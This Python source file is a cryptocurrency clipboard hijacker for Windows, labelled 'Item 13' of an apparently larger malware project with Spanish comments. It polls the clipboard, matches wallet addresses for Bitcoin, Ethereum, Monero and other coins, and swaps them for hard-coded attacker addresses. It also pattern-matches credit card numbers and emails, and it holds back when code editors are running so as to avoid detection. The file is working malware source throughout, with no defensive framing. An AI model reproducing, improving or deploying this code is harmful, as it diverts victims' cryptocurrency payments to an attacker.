"""
Advanced Clipboard Monitoring Module (Item 13)
Monitor clipboard for crypto addresses and replace them with attacker addresses
Includes regex patterns, logging, statistics, and smart replacement
"""

import time
import win32clipboard
import re
import logging
import json
import os
from datetime import datetime
import subprocess


# ===== ITEM 13: ADVANCED CLIPBOARD MONITORING =====

# Configuración de patrones crypto y direcciones de reemplazo
ATTACKER_ADDRESSES = {
    'ethereum': '0x742d35Cc6634C0532925a3b844Bc1e67B5B66788',  # Cambiar con dirección real
    'bitcoin': 'bc1qxy2kgdygjrsqtzq2n0yrf2493p83kkfjhx0wlh',  # Cambiar con dirección real
    'monero': '44AFFq5kSiGBoZ4NMDwYtN37ZHS1B6UvNQXWoKf2J91nJ9qZyZwMUB2CvzUAtkxTA47XtaisWDPCEmP2QJgk3ZJA',
}

# Patrones regex para detectar direcciones crypto
CRYPTO_PATTERNS = {
    'ethereum': r'0x[a-fA-F0-9]{40}',
    'bitcoin': r'(bc1|[13])[a-zA-HJ-NP-Z0-9]{25,62}',
    'monero': r'[448][0-9a-zA-Z]{94}([a-zA-Z0-9]{11})?',
    'ripple': r'r[a-zA-Z0-9]{25,34}',
    'litecoin': r'(^[LM3][a-km-zA-HJ-NP-Z1-9]{26,33}$)',
    'dogecoin': r'D{1}[5-9A-HJ-NM-Z]{1}[1-9A-HJ-NM-Z]{25,34}',
}

# Otros patrones útiles
OTHER_PATTERNS = {
    'email': r'[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}',
    'url': r'https?://(?:www\.)?[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}(?:/[^\s]*)?',
    'phone': r'(\+\d{1,3})?[\s.-]?\d{3}[\s.-]?\d{3}[\s.-]?\d{4}',
    'credit_card': r'[0-9]{4}[\s-]?[0-9]{4}[\s-]?[0-9]{4}[\s-]?[0-9]{4}',
}

# Aplicaciones donde NO hacer reemplazo (evitar problemas)
BLACKLISTED_APPS = [
    'notepad.exe', 'notepad++.exe',
    'code.exe',  # VS Code
    'vim.exe', 'gvim.exe',
    'emacs.exe',
    'pycharm.exe', 'idea.exe',
    'visual studio', 'devenv.exe',
]

# Configuración
ENABLE_CLIPPER = True
MONITOR_DELAY = 0.5  # Segundos
REPLACEMENT_DELAY = 2  # Segundos antes de reemplazar
ENABLE_LOGGING = True
LOG_FILE = 'clipboard_replacements.log'


class ClipperMonitor:
    """Monitoreo avanzado del clipboard con estadísticas"""

    def __init__(self):
        self.previous_clipboard = ""
        self.statistics = {
            'ethereum': 0,
            'bitcoin': 0,
            'monero': 0,
            'ripple': 0,
            'litecoin': 0,
            'dogecoin': 0,
            'email': 0,
            'url': 0,
            'other': 0,
        }
        self.changes_log = []
        self.setup_logging()

    def setup_logging(self):
        """Configurar logging de cambios"""
        if ENABLE_LOGGING:
            try:
                logging.basicConfig(
                    filename=LOG_FILE,
                    level=logging.INFO,
                    format='%(asctime)s - %(levelname)s - %(message)s'
                )
            except:
                pass

    def get_active_window(self):
        """Obtener nombre de ventana activa"""
        try:
            result = subprocess.run(
                ['powershell', '-Command',
                 '[System.Diagnostics.Process]::GetCurrentProcess().MainWindowTitle'],
                capture_output=True, text=True, timeout=2
            )
            return result.stdout.strip().lower()
        except:
            return ""

    def is_blacklisted_app(self):
        """Verificar si aplicación actual está en blacklist"""
        try:
            result = subprocess.run(['tasklist'], capture_output=True, text=True)
            for app in BLACKLISTED_APPS:
                if app.lower() in result.stdout.lower():
                    return True
        except:
            pass
        return False

    def detect_pattern_type(self, text):
        """Detectar qué tipo de patrón se encuentra en el texto"""
        detected_types = []

        for pattern_name, pattern in CRYPTO_PATTERNS.items():
            if re.search(pattern, text):
                detected_types.append(('crypto', pattern_name))

        for pattern_name, pattern in OTHER_PATTERNS.items():
            if re.search(pattern, text):
                detected_types.append(('other', pattern_name))

        return detected_types

    def replace_pattern(self, text, pattern_type):
        """Reemplazar patrón en texto"""
        if pattern_type in ATTACKER_ADDRESSES:
            pattern = CRYPTO_PATTERNS.get(pattern_type)
            replacement = ATTACKER_ADDRESSES[pattern_type]

            if pattern:
                replaced_text = re.sub(pattern, replacement, text)
                if replaced_text != text:
                    return replaced_text

        return text

    def log_replacement(self, original, replaced, pattern_type):
        """Registrar cambio realizado"""
        log_entry = {
            'timestamp': datetime.now().isoformat(),
            'pattern_type': pattern_type,
            'original_length': len(original),
            'replaced_length': len(replaced),
            'success': original != replaced,
        }
        self.changes_log.append(log_entry)

        if ENABLE_LOGGING:
            logging.info(f"Clipboard replaced: {pattern_type} - {original[:50]}... → {replaced[:50]}...")

    def get_statistics(self):
        """Obtener estadísticas de reemplazos"""
        return {
            'total_replacements': sum(self.statistics.values()),
            'by_type': self.statistics,
            'changes_logged': len(self.changes_log),
        }

    def monitor_clipboard_advanced(self):
        """
        Monitoreo avanzado del clipboard (Item 13)
        Detecta patrones, reemplaza inteligentemente, registra cambios
        """
        print("[+] Clipboard Monitor Avanzado iniciado")

        while ENABLE_CLIPPER:
            try:
                # Leer clipboard
                try:
                    win32clipboard.OpenClipboard()
                    current_text = win32clipboard.GetClipboardData()
                    win32clipboard.CloseClipboard()
                except TypeError:
                    time.sleep(MONITOR_DELAY)
                    continue

                if not current_text or current_text == self.previous_clipboard:
                    time.sleep(MONITOR_DELAY)
                    continue

                # Verificar blacklist de aplicaciones
                if self.is_blacklisted_app():
                    print("[*] App en blacklist, skipping clipboard")
                    self.previous_clipboard = current_text
                    time.sleep(MONITOR_DELAY)
                    continue

                # Detectar patrones
                detected = self.detect_pattern_type(current_text)

                if detected:
                    print(f"[+] Patrón detectado: {detected}")

                    # Esperar un poco antes de reemplazar (para evitar falsos positivos)
                    time.sleep(REPLACEMENT_DELAY)

                    # Reeplazar patrones
                    modified_text = current_text
                    for pattern_category, pattern_type in detected:
                        if pattern_category == 'crypto':
                            modified_text = self.replace_pattern(modified_text, pattern_type)
                            if modified_text != current_text:
                                self.statistics[pattern_type] += 1
                                self.log_replacement(current_text, modified_text, pattern_type)

                    # Actualizar clipboard si hubo cambio
                    if modified_text != current_text:
                        try:
                            win32clipboard.OpenClipboard()
                            win32clipboard.EmptyClipboard()
                            win32clipboard.SetClipboardText(modified_text)
                            win32clipboard.CloseClipboard()
                            print(f"[+] Clipboard reemplazado exitosamente")
                        except Exception as e:
                            print(f"[-] Error reemplazando clipboard: {e}")

                self.previous_clipboard = current_text
                time.sleep(MONITOR_DELAY)

            except Exception as e:
                print(f"[-] Error en clipboard monitor: {e}")
                time.sleep(1)

    def save_statistics(self, filepath='clipper_stats.json'):
        """Guardar estadísticas a archivo"""
        try:
            stats = {
                'statistics': self.statistics,
                'changes_log': self.changes_log,
                'timestamp': datetime.now().isoformat(),
            }
            with open(filepath, 'w') as f:
                json.dump(stats, f, indent=2)
            print(f"[+] Estadísticas guardadas: {filepath}")
        except Exception as e:
            print(f"[-] Error guardando estadísticas: {e}")


# Instancia global
_monitor = None


def start_clipper():
    """Iniciar monitoreo de clipboard (mantiene compatibilidad)"""
    global _monitor
    _monitor = ClipperMonitor()
    _monitor.monitor_clipboard_advanced()


def get_clipper_statistics():
    """Obtener estadísticas del clipper"""
    if _monitor:
        return _monitor.get_statistics()
    return None


def save_clipper_log():
    """Guardar log del clipper"""
    if _monitor:
        _monitor.save_statistics()
